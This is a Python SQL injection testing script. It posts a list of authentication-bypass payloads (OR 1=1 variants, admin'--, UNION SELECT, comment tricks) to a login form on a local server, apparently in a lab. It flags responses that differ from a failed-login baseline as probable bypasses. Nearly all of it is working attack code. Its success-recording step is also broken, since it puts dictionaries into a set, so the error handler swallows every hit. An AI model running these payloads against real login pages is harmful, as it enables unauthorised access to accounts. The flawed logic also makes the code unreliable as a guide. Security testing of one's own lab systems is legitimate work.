import requests
from urllib.parse import urljoin
import json
import sys
import os

target_url = "http://127.0.0.1:3000"
login_url = f"{target_url}/login"
results = []

print("=" * 60)
print("SQL INJECTION TESTING - NO DEPENDENCIES VERSION")
print("=" * 60)

# Step 1: Fetch login page to understand structure
print("\n[STEP 1] Fetching login page...")
try:
    resp = requests.get(login_url, timeout=10)
    print(f"Status: {resp.status_code}, Length: {len(resp.text)}")
    
    # Save raw HTML for analysis
    with open("/tmp/login_page_raw.html", "w") as f:
        f.write(resp.text)
    print("[*] Saved login page to /tmp/login_page_raw.html")
    
    # Look for form structure without bs4
    content = resp.text.lower()
    if 'form' in content and 'input' in content:
        print("[*] Found HTML form elements")
    else:
        print("[!] No standard form found - might be AJAX/JavaScript based")
        
except Exception as e:
    print(f"[!] Error fetching login page: {e}")

# Step 2: Test baseline authentication (should fail)
print("\n[STEP 2] Testing baseline (invalid credentials)...")
baseline_data = {'username': 'test@example.com', 'password': 'invalid123'}
baseline_resp = requests.post(login_url, data=baseline_data, allow_redirects=False, timeout=10)
print(f"Baseline Status: {baseline_resp.status_code}, Length: {len(baseline_resp.text)}")

# Step 3: Test various SQL injection payloads
print("\n[STEP 3] Testing SQL Injection payloads...")

payloads = [
    # Classic OR-based bypasses
    {'username': "' or '1'='1", 'password': 'anything'},
    {'username': "admin'--", 'password': ''},
    {'username': "' OR 1=1--", 'password': 'x'},
    {'username': "admin' /*", 'password': 'x'},
    {'username': "' OR '1'='1'--", 'password': ''},
    
    # Union-based (for information extraction)
    {'username': "admin' UNION SELECT 1,2--", 'password': 'x'},
    
    # Admin username variations
    {'username': 'admin', 'password': "' or '1'='1"},
    {'username': 'admin', 'password': "or 1=1--"},
    {'username': 'administrator', 'password': "' or '1'='1"},
    
    # Comment variations
    {'username': "' OR '1'='1'#", 'password': 'x'},
    {'username': "' OR ''='", 'password': 'x'},
    
    # NULL injection
    {'username': None, 'password': "or 1=1--"},
]

success_indicators = set()

for i, payload in enumerate(payloads):
    try:
        resp = requests.post(login_url, data=payload, allow_redirects=False, timeout=10)
        status = resp.status_code
        length = len(resp.text)
        cookies = resp.cookies.get_dict()
        
        # Check for successful indicators
        is_success = False
        success_reason = ""
        
        # Different response indicates potential auth success
        if status != 200 or length != len(baseline_resp.text):
            is_success = True
            success_reason = f"Different response (status={status}, len={length})"
        
        # Check for session cookies
        if 'session' in cookies or 'token' in cookies or 'auth' in str(resp.cookies).lower():
            is_success = True
            success_reason = "Session cookie detected"
        
        # Check response content for login/logout/dash/admin keywords
        resp_text = resp.text.lower()
        if any(keyword in resp_text for keyword in ['logout', 'dashboard', 'admin', 'welcome', 'signed out']):
            is_success = True
            success_reason = f"Success keywords found"
        
        if is_success:
            print(f"[!] PAYLOAD {i+1}: {payload}")
            print(f"    -> Status: {status}, Length: {length}, Cookies: {cookies}")
            print(f"    -> SUCCESS INDICATOR: {success_reason}")
            success_indicators.add((payload, resp.status_code, len(resp.text), cookies))
        else:
            print(f"[ ] Payload {i+1}: {payload} -> Status: {status}, Len: {length}")
            
    except Exception as e:
        print(f"[!] Error with payload {i+1}: {e}")

# Step 4: Analyze successful payloads
print("\n[STEP 4] Analysis Results")
if success_indicators:
    print(f"[*] Found {len(success_indicators)} potential successful injections!")
else:
    print("[*] No clear SQL injection bypass detected with tested payloads")
    print("[*] All responses may be returning same page - need to check cookies/sessions differently")

# Step 5: Check response content differences more carefully
print("\n[STEP 5] Deep dive on response differences...")
with open("/tmp/login_page_raw.html", "r") as f:
    login_content = f.read()

print(f"Login page contains 'username' field: {'username' in login_content.lower()}")
print(f"Login page contains 'email' field: {'email' in login_content.lower()}")
print(f"Login page contains 'password' field: {'password' in login_content.lower()}")
print(f"Login page contains 'form': {'form' in login_content.lower()}")

# Extract potential field names from the page
if 'name="' in login_content or 'id="' in login_content:
    print("[*] Found form fields in HTML")
else:
    print("[!] Page might use JavaScript/AJAX - check network requests")

print("\n" + "=" * 60)
print("Testing complete. See /tmp/login_page_raw.html for page source.")
print("=" * 60)
